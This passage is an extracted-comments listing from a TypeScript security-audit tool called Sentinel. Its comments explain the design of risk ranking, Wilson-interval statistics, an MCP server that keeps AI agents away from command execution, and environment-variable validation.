**Line 414** 

```
//   It also stays inside the "within a factor of two of 1.0" rule this
```

**Line 415** 

```
//   function is documented by, rather than quietly breaking it for a
```

**Line 416** 

```
//   signal that felt important.
```

**Line 419** (kept in code)

```
// CORROBORATION (L.6, Phase 11, docs/CORROBORATION.md).
```

**Line 420** (kept in code)

```
//
```

**Line 421** (kept in code)

```
//   A second detector agreeing on the same fact is evidence, and it is
```

**Line 422** (kept in code)

```
//   folded in here rather than into P(real) on purpose: it is a bounded
```

**Line 423** (kept in code)

```
//   nudge on impact, not an inference about the detector's accuracy, exactly
```

**Line 424** (kept in code)

```
//   as KEV above is. Both multipliers stay within the "factor of two of 1.0"
```

**Line 425** (kept in code)

```
//   rule this function is documented by, and both stay BELOW the KEV 2.0 -
```

**Line 426** (kept in code)

```
//   which is correct, because "a government agency observed this being
```

**Line 427** (kept in code)

```
//   exploited" is stronger evidence than "two of my own detectors agree".
```

**Line 428** (kept in code)

```
//
```

**Line 429** (kept in code)

```
//   different-input (host config plus an off-machine scan) is rated above
```

**Line 430** (kept in code)

```
//   same-input (two readers of the same file) because only the first pair is
```

**Line 431** (kept in code)

```
//   genuinely independent - see docs/CORROBORATION.md sec 5.
```

**Line 432** (kept in code)

```
//
```

**Line 433** (kept in code)

```
//   NOT YET WIRED INTO THE DEFAULT RANKING. The pipeline still calls plain
```

**Line 434** (kept in code)

```
//   byRisk; this fires only through byRiskCorroborated, which nothing ships
```

**Line 435** (kept in code)

```
//   through until the corpus shows corroborated findings are more often
```

**Line 436** (kept in code)

```
//   real. RESUME(corroboration-measured).
```

**Line 443** 

```
/** Heuristics for the signals, from a path. Cheap, and honest about being rough. */
```

**Line 460** 

```
/** Expected loss. Comparable across findings; the absolute value means nothing. */
```

**Line 465** 

```
/** One sentence a person can check. */
```

**Line 469** 

```
/**
 * Score one finding.
 *
 * WHY THE EXPLANATION IS PART OF THE RETURN VALUE
 *   A ranking a reviewer cannot interrogate is a ranking they will not
 *   trust, and rightly. Every number here is reconstructible from the
 *   sentence, which is the property "cosine distance 0.71" does not have -
 *   the same argument made in 6.9 for choosing a deterministic retriever.
 */
```

**Line 487** 

```
// The finding's own knownExploited wins if the caller did not say. A caller
```

**Line 488** 

```
// that passes it explicitly - a test, or a future re-scoring path - is
```

**Line 489** 

```
// still in charge.
```

**Line 515** 

```
/**
 * Order findings by expected loss, worst first.
 *
 * Ties break on severity, so the order stays stable and predictable when two
 * findings genuinely score alike.
 */
```

**Line 532** (kept in code)

```
/**
 * Like byRisk, but first cross-checks the whole set for corroboration (L.6)
 * and folds each finding's tier into its exposure signals, so a finding two
 * detectors independently agree on ranks above an identical one that stands
 * alone.
 *
 * MEASURED, AND CORRECTLY NOT SHIPPED
 *   The question docs/CORROBORATION.md sec 6 step 2 poses - are corroborated
 *   findings more often real than uncorroborated ones? - has now been measured.
 *   `npm run evaluate -- --model` on the 100-case corpus reported ZERO
 *   corroborated findings (same-input 0/0, different-input 0/0), so no tier is
 *   justified and this function stays unused: byRisk is the default, and the
 *   multipliers in exposureOf are a documented no-op.
 *
 *   The zero is structural, not a shortfall. The source corpus runs only the
 *   secret and model detectors; there is no host audit or scan on a source file
 *   for the different-input tier, and audit.ts dedupes a model finding that
 *   lands on a scanner's credential before corroboration could pair them. So
 *   this corpus cannot exercise corroboration by construction.
 *
 *   RESUME(corroboration-corpus) KNOWN
 *     The only thing that could justify the multiplier is a purpose-built
 *     multi-detector corpus - a host with ports a scan also sees, a dependency
 *     in both a lockfile and the installed set, labelled real/not-real - where
 *     corroboration can actually occur. Build that and re-run the lift measure
 *     (src/eval/corroboration-lift.ts) before wiring byRiskCorroborated in.
 *     Until then the mechanism stays built, tested, and unused.
 */
```

**Line 574** 

```
/**
 * The minimum probability at which this tool is willing to stop somebody's
 * merge.
 *
 * Set at the Wilson lower bound a detector reaches with a genuinely strong
 * record, which today only the mechanically verifiable detectors do. It is a
 * threshold on EVIDENCE, deliberately not on expected loss: see the note at
 * the top of this file for why the two are different decisions.
 */
```

**Line 585** 

```
/**
 * May this finding fail a commit status?
 *
 * The rule 6.7 applies, now stated once and testable, rather than implied by
 * a confidence string comparison scattered through the review code.
 *
 * Note what is deliberately absent: severity. A CRITICAL the tool is only
 * 21% sure about does not block, and a MEDIUM it can prove does. The question
 * is not how bad it would be if true; it is whether the evidence justifies
 * imposing a cost on somebody else.
 */
```

**Line 600** 

```
// An opinion never blocks, whatever its severity or its detector's record.
```

## src/lib/rule-citations.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  L.8b  THE CORPUS, FOR THE BROWSER
 * ===========================================================================
 *
 *  WHY THIS EXISTS RATHER THAN IMPORTING 06-ai/rules.ts
 *    That module reads rules/corpus.json from disk with fs, which is right
 *    on the server and impossible in a browser. Importing it from a React
 *    component would break the build, and working around that by duplicating
 *    the citations into a second table would guarantee they drift.
 *
 *    So the JSON itself is imported, and reduced to the two fields the
 *    report needs. One source of truth, two readers.
 *
 *  WHAT THIS COSTS
 *    The whole corpus lands in the client bundle, since a bundler cannot
 *    drop unused keys from a JSON import - about 10KB before compression for
 *    the roughly 1KB actually used. Worth it to keep one file authoritative.
 *    If the corpus grows past a few hundred rules, serve this from an
 *    endpoint instead.
 *
 *  NOTHING SECRET IS SHIPPED. The corpus is detection methodology in a
 *  public repository, not credentials. It is worth being deliberate about
 *  that rather than discovering it later.
 */
```

## src/lib/statistics.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  L.4  STATISTICS - how confident the numbers are entitled to be
 * ===========================================================================
 *
 *  THE PROBLEM THIS FIXES, WHICH IS AN OVERCLAIM WE WERE ALREADY MAKING
 *    The evaluation harness reports:
 *
 *        true positives   7
 *        false positives  0
 *        precision        100.0%
 *
 *    "100%" is a point estimate from SEVEN observations, and it is presented
 *    as though it were a property of the detector. It is not. It is one
 *    sample, and a small one.
 *
 *    The right question is not "what was the rate" but "what rates are
 *    CONSISTENT with having seen 7 out of 7". The answer is a wide range, and
 *    a security tool that quotes the top of that range as its accuracy is
 *    doing the same thing it criticises a model for: stating a confident
 *    number without evidence proportional to the confidence.
 *
 *  ===========================================================================
 *  WHY NOT THE OBVIOUS FORMULA
 *  ===========================================================================
 *    The textbook interval is the Wald, or normal approximation:
 *
 *        p +/- z * sqrt( p(1-p) / n )
 *
 *    It is what most people reach for, and it is wrong exactly where this
 *    project needs it. With p = 1 (every prediction correct):
 *
 *        sqrt( 1 * 0 / n ) = 0
 *
 *    so the interval is [1, 1]. Seven correct answers out of seven, and the
 *    formula reports absolute certainty with zero width. It collapses at
 *    p = 0 the same way, and at small n it happily produces bounds below 0
 *    or above 1, which are not probabilities.
 *
 *    A perfect score is precisely the case a detector will most often be in
 *    on a small corpus, so the failure is not an edge case here, it is the
 *    normal case.
 *
 *  ===========================================================================
 *  THE WILSON SCORE INTERVAL
 *  ===========================================================================
 *    Wilson (1927) inverts the test rather than approximating the estimate.
 *    Instead of asking "given p-hat, what values are nearby", it asks "for
 *    which true values of p would observing p-hat not be surprising", and
 *    solves that inequality for p.
 *
 *    Writing p-hat = x/n and z for the normal quantile:
 *
 *                  p-hat + z^2/(2n)            z            /  p-hat(1-p-hat)     z^2   \
 *        centre =  ----------------    half = -------- sqrt| ---------------- + ------- |
 *                    1 + z^2/n                1 + z^2/n     \        n           4n^2  /
 *
 *        interval = centre +/- half
 *
 *    Two properties fall out of that, and both matter here:
 *
 *      IT NEVER COLLAPSES.  The z^2/(2n) term in the numerator pulls the
 *                           centre away from the boundary, so 7 out of 7
 *                           gives a centre near 0.82 rather than 1.0, and a
 *                           real width around it.
 *
 *      IT STAYS IN [0,1].   The bounds are the roots of a quadratic in p that
 *                           cannot leave the unit interval, so no clamping is
 *                           needed to keep the answer a probability.
 *
 *    The effect on this project's own numbers:
 *
 *        7 of 7   ->  95% CI [0.646, 1.000]     "at least 65%", not "100%"
 *        70 of 70 ->  95% CI [0.948, 1.000]     the same score, ten times the
 *                                               evidence, a far stronger claim
 *
 *    That comparison is the argument for a larger corpus, stated in numbers
 *    rather than as an intuition that more cases would be better.
 *
 *  WHY THE LOWER BOUND IS WHAT GETS USED ELSEWHERE
 *    L.5 ranks findings by the probability a detector is right. Using the
 *    point estimate would let a detector with one lucky observation outrank
 *    one with a hundred solid ones. The lower bound is pessimistic in
 *    proportion to ignorance: it rises as evidence accumulates, so a detector
 *    earns its ranking rather than claiming it.
 *
 *    This is the same idea as the lower confidence bound used to rank items
 *    by rating when some have very few votes, and the same instinct as an
 *    upper confidence bound in bandit problems, with the sign flipped because
 *    here optimism is the dangerous direction.
 */
```

**Line 93** 

```
/**
 * Normal quantiles for the confidence levels this project uses.
 *
 * A table rather than an inverse normal CDF: three levels are needed, the
 * values are standard, and a hand-rolled approximation of the inverse error
 * function would be a source of quiet inaccuracy in exchange for generality
 * nothing asks for.
 */
```

**Line 109** 

```
/** x / n, the naive rate. Reported, but never used for a decision. */
```

**Line 113** 

```
/** Observations behind it, so a reader can judge the width themselves. */
```

**Line 118** 

```
/**
 * The Wilson score interval for a proportion.
 *
 * @param successes how many times it was right
 * @param trials    how many times it was asked
 */
```

**Line 140** 

```
// NO OBSERVATIONS MEANS NO INFORMATION, AND THE INTERVAL SAYS SO.
```

**Line 141** 

```
//   [0, 1] is the whole range: the rate could be anything. Returning 0, or
```

**Line 142** 

```
//   1, or NaN would each be a claim, and there is nothing here to claim
```

**Line 143** 

```
//   from. Note the contrast with the harness in eval/2, which scores a
```

**Line 144** 

```
//   detector that FOUND nothing at zero - that is a measurement of a
```

**Line 145** 

```
//   detector that ran, not an absence of measurement.
```

**Line 161** 

```
// The arithmetic keeps these inside [0,1], so the clamp is belt and
```

**Line 162** 

```
// braces against floating point drift at the boundaries rather than a
```

**Line 163** 

```
// correction for the formula.
```

**Line 171** 

```
/**
 * The pessimistic estimate: what the rate is at least, with the given
 * confidence.
 *
 * This is the number to rank on. It punishes small samples automatically,
 * which is what stops one lucky observation outranking a hundred solid ones.
 */
```

**Line 186** 

```
/**
 * A point estimate that behaves sensibly with almost no data.
 *
 * (x + 1/2) / (n + 1), the Jeffreys posterior mean under a Beta(1/2, 1/2)
 * prior.
 *
 * WHY NOT JUST x/n
 *   With n = 0 it is 0/0. With x = n it is exactly 1, and a probability of
 *   exactly 1 propagates through a product as "certain", which is a claim no
 *   finite sample can support. Both are cases this code meets constantly,
 *   because a new detector starts with no observations at all.
 *
 * WHY BETA(1/2, 1/2) RATHER THAN THE UNIFORM BETA(1, 1)
 *   The uniform prior, giving (x+1)/(n+2), is Laplace's rule and is the more
 *   familiar choice. It pulls harder toward 1/2, which is a strong opinion:
 *   it says a detector is probably a coin flip until shown otherwise.
 *
 *   Jeffreys is the non-informative prior for a proportion - it is invariant
 *   under reparameterisation, so it does not smuggle in a scale-dependent
 *   assumption - and it pulls more gently. For a detector that is genuinely
 *   near-perfect, which the deterministic ones are, that is the better
 *   default.
 */
```

**Line 213** 

```
/** Format an interval for a report. */
```

## src/main.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * Entry point: mount React into the single div in index.html.
 *
 * The ErrorBoundary wraps App rather than living inside it, so it still
 * catches a throw from App's own top level - a boundary cannot catch its own
 * children's errors if it IS one of them. See C7.2 for why this app needs one.
 */
```

## src/mcp/client.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  M.1  API CLIENT - the one place this server talks to Sentinel
 * ===========================================================================
 *
 *  WHY THE MCP SERVER CALLS THE HTTP API RATHER THAN IMPORTING THE CODE
 *    Importing runAudit() directly would be shorter. It would also mean the
 *    MCP server bypasses every check the HTTP layer performs: rate limiting,
 *    budget admission, IP reputation, scope enforcement, the security log.
 *
 *    Those are not incidental to the endpoint. They ARE the endpoint. A
 *    second door into the same room, without the locks, is how a security
 *    boundary quietly stops existing.
 *
 *    So this speaks HTTP, exactly like any other client, and is subject to
 *    everything any other client is subject to. It also means the MCP server
 *    can run somewhere else entirely - which is what Phase 4 needs.
 *
 *  EDIT THIS FILE WHEN
 *    - the API base URL or auth header shape changes
 *    - a new endpoint needs calling
 */
```

**Line 53** 

```
/**
 * One request, with the error handling every tool would otherwise repeat.
 *
 * WHY THE ERRORS CARRY A `hint`
 *   The caller here is a language model, not a person reading a stack trace.
 *   "401 Unauthorized" tells it nothing it can act on. "Your token was
 *   rejected - it may be revoked or expired; ask the operator to mint a new
 *   one" tells it what to say to the human, which is the only useful next
 *   step it has.
 */
```

**Line 103** 

```
/** What a model should DO about each failure, rather than what it is called. */
```

## src/mcp/index.ts

[Back to top](#table-of-contents)

**Line 2** 

```
/**
 * ===========================================================================
 *  M.0  sentinel-mcp-server - Sentinel as tools any agent can call
 * ===========================================================================
 *
 *  WHAT THIS IS
 *    A Model Context Protocol server. It exposes the audit engine as tools,
 *    so an assistant can audit code, scan a URL and read past findings
 *    without a browser and without anyone pasting output around.
 *
 *  WHY stdio AND NOT HTTP, FOR NOW
 *    stdio runs this as a subprocess of the client on the operator's own
 *    machine. Nothing listens on a port, so there is no new attack surface
 *    and no TLS to get wrong.
 *
 *    That does NOT skip the authentication story: this process still calls
 *    the Sentinel HTTP API with a scoped bearer token, so every request is
 *    authenticated, scoped, rate limited and budgeted exactly as any other
 *    client's would be. Phase 4 adds a streamable HTTP transport for remote
 *    use; the tools below do not change when it does.
 *
 *  THE RULE THAT SHAPES EVERY TOOL HERE
 *    NOTHING IN THIS FILE CAN REACH /api/execute.
 *
 *    Command execution has been operator-only, behind a real human login, for
 *    the life of this project. An agent holding a long-lived credential and
 *    deciding on its own to run a shell command is precisely the failure this
 *    boundary exists to prevent. No tool is offered, no scope permits it, and
 *    a CHECK constraint in db/migrations/140 refuses to mint a token that
 *    could. Three locks, because this is the one that must not fail.
 *
 *  LOGGING
 *    stderr only, never stdout. On stdio, stdout IS the protocol channel - a
 *    stray console.log corrupts the JSON-RPC stream and the client sees a
 *    parse error rather than anything that hints at the cause.
 *
 *  EDIT THIS FILE WHEN
 *    - a tool is added, removed, or its description needs sharpening
 *    - the transport changes
 */
```

**Line 52** 

```
/**
 * Turn any failure into something the model can act on.
 *
 * Errors are reported INSIDE the result with isError, not thrown as protocol
 * errors. A protocol error aborts the exchange; a tool error is a message the
 * model reads and can respond to - which is what "the token expired" should
 * be, since the model can tell the human exactly that.
 */
```

**Line 69** 

```
// ---------------------------------------------------------------------------
```

**Line 70** 

```
//  M.2  sentinel_audit_code
```

**Line 71** 

```
// ---------------------------------------------------------------------------
```

**Line 124** 

```
// it records an inspection and spends budget
```

**Line 127** 

```
// it calls a model provider
```

**Line 176** 

```
// ---------------------------------------------------------------------------
```

**Line 177** 

```
//  M.3  sentinel_scan_url
```

**Line 178** 

```
// ---------------------------------------------------------------------------
```

**Line 245** 

```
// ---------------------------------------------------------------------------
```

**Line 246** 

```
//  M.4  sentinel_budget_status
```

**Line 247** 

```
// ---------------------------------------------------------------------------
```

**Line 305** 

```
// ---------------------------------------------------------------------------
```

**Line 306** 

```
//  M.5  sentinel_list_inspections
```

**Line 307** 

```
// ---------------------------------------------------------------------------
```

**Line 308** 

```
//
```

**Line 309** 

```
//  WHY THESE THREE TOOLS EXIST NOW AND NOT BEFORE
```

**Line 310** 

```
//    Until Phase 1 an audit was a JSON document returned once and forgotten,
```

**Line 311** 

```
//    so there was nothing to list, fetch or search. These are the reading
```

**Line 312** 

```
//    half of the tool surface, and they only became possible when findings
```

**Line 313** 

```
//    became rows.
```

**Line 314** 

```
//
```

**Line 315** 

```
//  WHY READ TOOLS MATTER MORE THAN THEY LOOK
```

**Line 316** 

```
//    Without them an assistant can only audit, which means it re-audits.
```

**Line 317** 

```
//    Asked "is the login code still vulnerable" it would spend money and
```

**Line 318** 

```
//    tokens re-analysing a file that was audited an hour ago, instead of
```

**Line 319** 

```
//    looking up what was already found. Reading is free; auditing is not.
```

**Line 387** 

```
// The route answers `available: false` rather than erroring when no
```

**Line 388** 

```
// database is configured, so that a caller can tell "nothing stored
```

**Line 389** 

```
// yet" apart from "this feature is off". Passing that distinction on.
```

**Line 427** 

```
// ---------------------------------------------------------------------------
```

**Line 428** 

```
//  M.6  sentinel_get_inspection
```

**Line 429** 

```
// ---------------------------------------------------------------------------
```

**Line 466** 

```
// THE STORED REPORT USES THE MODEL'S OWN FIELD NAMES.
```

**Line 467** 

```
//   `domain` and `finding`, because that is what the audit schema in
```

**Line 468** 

```
//   src/constants.ts asks the model for. Every other tool here speaks
```

**Line 469** 

```
//   `category` and `summary`.
```

**Line 470** 

```
//
```

**Line 471** 

```
//   Passing the raw shape through would mean an assistant that calls
```

**Line 472** 

```
//   sentinel_audit_code and sentinel_get_inspection sees two different
```

**Line 473** 

```
//   vocabularies for the same thing, and has to know which tool it
```

**Line 474** 

```
//   asked. Normalising here keeps one shape across the whole surface.
```

**Line 475** 

```
//
```

**Line 476** 

```
//   Caught by calling the tool rather than by reading it: the output
```

**Line 477** 

```
//   schema rejected the response with "expected string, received
```

**Line 478** 

```
//   undefined at findings[0].category".
```

**Line 511** 

```
// ---------------------------------------------------------------------------
```

**Line 512** 

```
//  M.7  sentinel_search_weaknesses
```

**Line 513** 

```
// ---------------------------------------------------------------------------
```

**Line 602** 

```
/**
 * Markdown for the human reading the transcript.
 *
 * Both formats go out on every call: `content` is prose a person can read,
 * `structuredContent` is the same data typed, for a client that wants to
 * process it. Findings are ordered worst first, because that is the only
 * order that matters in a security report - the same reason `weakness` stores
 * gravity_order alongside the severity word.
 */
```

**Line 646** 

```
// stderr, never stdout - stdout carries the protocol.
```

## src/server/01-config/env.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  1.1  ENVIRONMENT - read settings, then refuse to start if they are wrong
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Loads .env, picks the AI provider, and validates that the settings the
 *    server cannot run without are actually present.
 *
 *  WHY IT EXISTS
 *    A missing setting should stop the server with a sentence naming the
 *    setting - not crash later, deep inside a library, thousands of lines
 *    from the real mistake. Everything here runs once, at import time.
 *
 *  WHY IT IS FIRST
 *    Every other module reads its configuration from here, so this is the
 *    root of the dependency tree. It must not import from anywhere else in
 *    src/server, or the validation could run after the thing it validates.
 *
 *  WHY VALIDATION IS A FUNCTION, NOT AN IMPORT SIDE EFFECT
 *    It used to run - and call process.exit(1) - the moment this module was
 *    imported. That made the whole server untestable: importing ANY module,
 *    however pure, transitively reached this one and killed the test process.
 *
 *    The test suite found that on its first run. It is a good example of a
 *    general rule: a module that DOES something when you import it cannot be
 *    reasoned about in isolation. Reading configuration at import time is
 *    fine; acting on it is not. The entry point now calls
 *    validateEnvironment() explicitly, so the exit is a decision the program
 *    makes rather than a side effect of a file being loaded.
 *
 *  EDIT THIS FILE WHEN
 *    - a new setting becomes mandatory (add it to REQUIRED_VARS)
 *    - you add a third AI provider (extend AI_PROVIDERS and providerFor)
 */
```

**Line 38** 

```
/** The providers this server knows how to talk to. */
```

**Line 48** 

```
// ---------------------------------------------------------------------------
```

**Line 49** 

```
// 1.1.0  Reading settings safely - blank means ABSENT
```

**Line 50** 

```
// ---------------------------------------------------------------------------
```

**Line 51** 

```
/**
 * .env files are edited by hand, and "leave it blank to use the default" is
 * the natural way to turn a setting off. .env.example says exactly that.
 *
 * But `process.env.X ?? fallback` only falls back on UNDEFINED. A blank line
 * in .env produces "", which is defined, so the default never applies:
 *
 *     PUBLIC_MODEL=          ->  ""     -> the server asks for a model named ""
 *     AUDIT_MAX_TOKENS=      ->  Number("") === 0  -> a zero-token ceiling
 *     MONTHLY_BUDGET_USD=    ->  0      -> every audit refused, budget exhausted
 *
 * The first of those shipped: a banner reading "Demo model :" with nothing
 * after it, and audits failing on an empty model name. The documented way to
 * use the setting was the way to break it.
 *
 * These helpers treat blank and whitespace as absent, and - for numbers -
 * treat unparseable values as absent too, since NaN silently poisons every
 * comparison it touches.
 */
```

**Line 82** 

```
/** A comma-separated setting, with blank entries dropped. */
```

**Line 90** 

```
// ---------------------------------------------------------------------------
```

**Line 91** 

```
// 1.1.1  Which provider is primary
```

**Line 92** 

```
// ---------------------------------------------------------------------------
```

**Line 93** 

```
// The audit is one structured-output call, so the provider is swappable. Qwen
```

**Line 94** 

```
// is reached through its OpenAI-compatible endpoint, which supports the forced
```

**Line 95** 

```
// function call the audit relies on. Which key is required depends on this.
```

**Line 98** 

```
/**
 * Which provider serves a model, inferred from its name.
 *
 * Dispatching on the MODEL rather than on AI_PROVIDER is deliberate: the model
 * ladder (6.1) can span both providers within one session, so a single global
 * setting cannot answer "who serves this particular call".
 */
```

**Line 105** 

```
/**
 * Model-name prefixes served by the OPENAI-COMPATIBLE client.
 *
 * "qwen" is not the only thing that path can serve, and treating it as such
 * was a real trap. Alibaba Model Studio hosts DeepSeek from the same endpoint
 * with the same key, so switching AUDIT_MODEL to a deepseek name is correct
 * in every visible way - and it failed with "No ANTHROPIC_API_KEY
 * configured", because the dispatch below fell through to Anthropic on a name
 * that did not begin with "qwen".
 *
 * The error named the wrong provider, the wrong variable, and a key the user
 * had no reason to own. Add a prefix here when pointing at another
 * OpenAI-compatible vendor whose names do not start with one of these.
 */
```

**Line 119** 

```
// kimi/moonshot join qwen and deepseek: Alibaba Model Studio resells Moonshot's
```

**Line 120** 

```
// Kimi models on the SAME OpenAI-compatible endpoint and the SAME key, so a
```

**Line 121** 

```
// switch to a Kimi model is a pure AUDIT_MODEL change - but only if its name
```

**Line 122** 

```
// routes here rather than falling through to Anthropic. The match is
```

**Line 123** 

```
// case-insensitive because vendors spell these inconsistently (e.g. a
```

**Line 124** 

```
// "Moonshot-Kimi-..." name would miss a case-sensitive "moonshot" prefix).
```

**Line 134** 

```
// ---------------------------------------------------------------------------
```

**Line 135** 

```
// 1.1.2  Which keys we actually have
```

**Line 136** 

```
// ---------------------------------------------------------------------------
```

**Line 137** 

```
/**
 * FUNCTIONS, NOT CONSTANTS - and the bug that made the difference matter.
 *
 * These used to be `const hasQwenKey = Boolean(process.env.QWEN_API_KEY)`,
 * evaluated the instant this module was imported. Anything that reached
 * 01-config transitively - which is nearly everything - froze the answer
 * before a caller had a chance to set the variable.
 *
 * That is the SAME mistake environmentProblems() made and this file already
 * documents: reading configuration at import time rather than when someone
 * asks. It was found by an end-to-end test that set QWEN_API_KEY in its
 * setup, after the import graph had already been walked, and got "No
 * QWEN_API_KEY configured" from a process where the variable was plainly set.
 *
 * In production it looks harmless because nothing changes the environment
 * after startup. It is still the wrong shape, and the wrong shape is what
 * makes a thing untestable.
 */
```

**Line 158** 

```
/** Can this server run an audit at all? Reported at startup, enforced at call time. */
```

**Line 161** 

```
// ---------------------------------------------------------------------------
```

**Line 162** 

```
// 1.1.3  Fail fast, with the fix in the message
```

**Line 163** 

```
// ---------------------------------------------------------------------------
```

**Line 164** 

```
/**
 * Nothing is unconditionally required any more.
 *
 * SUPABASE_URL and SUPABASE_SERVICE_ROLE_KEY used to be. Authentication is
 * now argon2id plus a sessions table this project owns (5.5, 5.6), so a
 * third-party service is no longer part of starting up.
 */
```

**Line 173** 

```
/**
 * Every reason this server must refuse to start, as a list of sentences.
 *
 * Pure: it reads process.env and returns problems. It never exits, never
 * logs, and can therefore be tested. `validateEnvironment` below is the thin
 * wrapper that turns those problems into an exit.
 */
```

**Line 183** 

```
// Read process.env HERE rather than using the module-level constants above.
```

**Line 184** 

```
// Those are captured once at import, so a function that consulted them would
```

**Line 185** 

```
// return the same answer forever regardless of its input - which is not what
```

**Line 186** 

```
// "pure" means, and made this untestable. The constants stay for the rest of
```

**Line 187** 

```
// the app, which reads configuration once at startup by design.
```

**Line 202** 

```
// A MISSING PROVIDER KEY IS NO LONGER FATAL, and that is a deliberate
```

**Line 203** 

```
// change rather than a relaxation of standards.
```

**Line 204** 

```
//
```

**Line 205** 

```
// This check made sense when calling a model was the whole of the backend.
```

**Line 206** 

```
// It is not any more: authentication, history, budgets, tokens, the event
```

**Line 207** 

```
// log and every database route work without ever contacting a provider. So
```

**Line 208** 

```
// refusing to boot punished the operator for a capability most requests
```

**Line 209** 

```
// never touch - and blocked development entirely whenever a key was being
```

**Line 210** 

```
// rotated.
```

**Line 211** 

```
//
```

**Line 212** 

```
// Audits now refuse at CALL time, with a message naming the missing
```

**Line 213** 

```
// variable, which is where the problem actually is. Startup says so once,
```

**Line 214** 

```
// loudly, in the banner (8.2), so nobody is surprised later.
```

**Line 215** 

```
//
```

**Line 216** 

```
// The general rule: fail fast on what makes the service WRONG, not on what
```

**Line 217** 

```
// makes one feature unavailable.
```

**Line 219** 

```
// A model name is only usable if ITS provider has a key.
```

**Line 220** 

```
//
```

**Line 221** 

```
// The ladder drops tiers it cannot serve (6.1), but PUBLIC_MODEL and
```

**Line 222** 

```
// AUDIT_MODEL bypass that filter entirely - so setting them to Claude models
```

**Line 223** 

```
// while AI_PROVIDER=qwen used to start cleanly, print
```

**Line 224** 

```
//
```

**Line 225** 

```
//     Model ladder : qwen-flash -> qwen-plus >20k     (correct)
```

**Line 226** 

```
//     Demo model   : claude-haiku-4-5                 (impossible)
```

**Line 227** 

```
//
```

**Line 228** 

```
// ...and then 404 on every single request, because DashScope was being asked
```

**Line 229** 

```
// for a Claude model. The banner showed the contradiction and nothing
```

**Line 230** 

```
// objected. Two settings that cannot both be true is exactly what startup
```

**Line 231** 

```
// validation is for.
```

**Line 234** 

```
// blank means "use the provider default" - fine
```

**Line 244** 

```
// The same trap one level down: if every ladder tier is dropped for want of a
```

**Line 245** 

```
// key, the ladder silently becomes empty and everything falls back to one
```

**Line 246** 

```
// model. Better to say so than to let it look like the ladder is working.
```

**Line 264** 

```
/**
 * Refuse to start if anything is wrong. Called once, explicitly, by the entry
 * point - see the header for why this is not an import side effect.
 */
```

**Line 274** 

```
// ---------------------------------------------------------------------------
```

**Line 275** 

```
// 1.1.4  Plain flags other modules read
```

**Line 276** 

```
// ---------------------------------------------------------------------------
```

**Line 278** 

```
/**
 * Exactly `npm run dev` (which forces NODE_ENV=development). Deliberately NOT
 * "anything but production": the test runner sets NODE_ENV=test, and tests must
 * see production-like security behaviour, not the dev conveniences keyed here.
 */
```

**Line 286** 

```
/**
 * The interface to bind to.
 *
 *  THE DEFAULT IS 0.0.0.0, AND THAT IS WIDER THAN MOST PEOPLE EXPECT.
 *    Every interface: loopback, ethernet, wifi. On a laptop joined to a
 *    university or coffee-shop network, the application is reachable by
 *    everyone else on it, and the login form is served over plain HTTP.
 *
 *  IT STAYS 0.0.0.0 ANYWAY, deliberately, because the container needs it.
 *    Inside Docker, binding to 127.0.0.1 binds to the CONTAINER's loopback,
 *    so the published port maps to nothing and the service is unreachable
 *    with no error to explain it. Changing this default to be safer on a
 *    laptop would silently break every deployment.
 *
 *    So the default is the one that cannot break, and the banner says loudly
 *    what it means. HOST=127.0.0.1 is the right setting for development on a
 *    machine on somebody else's network.
 */
```

**Line 309** 

```
/**
 * The interactive operator shell (a real PTY over a WebSocket, 8.5). This is a
 * DELIBERATE hole in the no-arbitrary-commands posture (3.6), so it is its own
 * switch, separate from CLI_EXECUTION_ENABLED, and OFF by default. It is for a
 * trusted, non-public host the operator owns (e.g. a box reached only over a
 * private tailnet). It never widens for a public visitor - the socket still
 * demands an allowlisted operator session - but where the allowlisted scanner
 * runner refuses anything but a fixed command, this runs whatever is typed. Turn
 * it on only where "an operator can run any command" is a thing you intend.
 */
```

**Line 322** 

```
/**
 * The operator terminal's second password (client-side UX lock, C8.11). NOT a
 * security boundary - /api/execute enforces an operator session regardless - so
 * it lives in plain .env and is served only to operators via /api/runtime, not
 * built into the public bundle and never prefixed VITE_. Default keeps the
 * historical value so an install that sets nothing behaves as before.
 */
```

**Line 334** 

```
/**
 * Network scanning (7.9, 3.14).
 *
 *  SEPARATE FROM CLI_EXECUTION_ENABLED ON PURPOSE. They are different
 *  permissions with different consequences: one runs dependency auditors
 *  against this project's own files, the other sends packets to other
 *  machines. Somebody who wants `npm audit` from the interface should not
 *  get a port scanner as a side effect of the same switch.
 *
 *  === true, not a truthiness check. Any other value, including "1" or
 *  "yes", leaves it off - the safe direction for a flag whose consequence is
 *  traffic aimed at other people's computers.
 */
```

**Line 349** 

```
/**
 * Host self-audit (7.13, 3.15-3.19).
 *
 *  READS THIS MACHINE, THE ONE RUNNING SENTINEL. Separate from SCANNING_ENABLED
 *  because the consequence is different again: this sends no packets to anyone
 *  and touches no other host, it runs fixed read-only probes against the local
 *  box (its sshd config, listening ports, file modes, installed packages). It
 *  is still off by default and operator-only, because the report it produces -
 *  where the private keys are, which ports face the network - is a map an
 *  attacker would value, and because it names Sentinel's own .env.
 *
 *  === true, not a truthiness check, for the same reason as the others: only
 *  the exact word turns it on.
 */
```

## src/server/01-config/limits.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  1.2  LIMITS - every number that decides "how much" or "how many"
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Collects every tunable ceiling in one place: payload sizes, token caps,
 *    dollar budgets, and the public-demo switch.
 *
 *  WHY IT EXISTS
 *    These numbers used to be scattered through a 2,000-line file, which made
 *    two questions hard to answer: "what are all the limits?" and "if I change
 *    this, what else moves?" Both are now answered by reading one screen.
 *
 *  THE TWO-TIER RULE
 *    Almost everything here comes in pairs - a PUBLIC_ value and an operator
 *    value. Anonymous visitors spend the owner's money, so they get the
 *    smaller half of every pair. Keep that shape when adding a limit.
 *
 *  EDIT THIS FILE WHEN
 *    - you want the demo to be more or less generous
 *    - you are tuning cost (AUDIT_MAX_TOKENS is the strongest lever - output
 *      tokens dominate the bill; see docs/COST-MODEL.md)
 */
```

**Line 27** 

```
// ---------------------------------------------------------------------------
```

**Line 28** 

```
// 1.2.1  Public demo mode
```

**Line 29** 

```
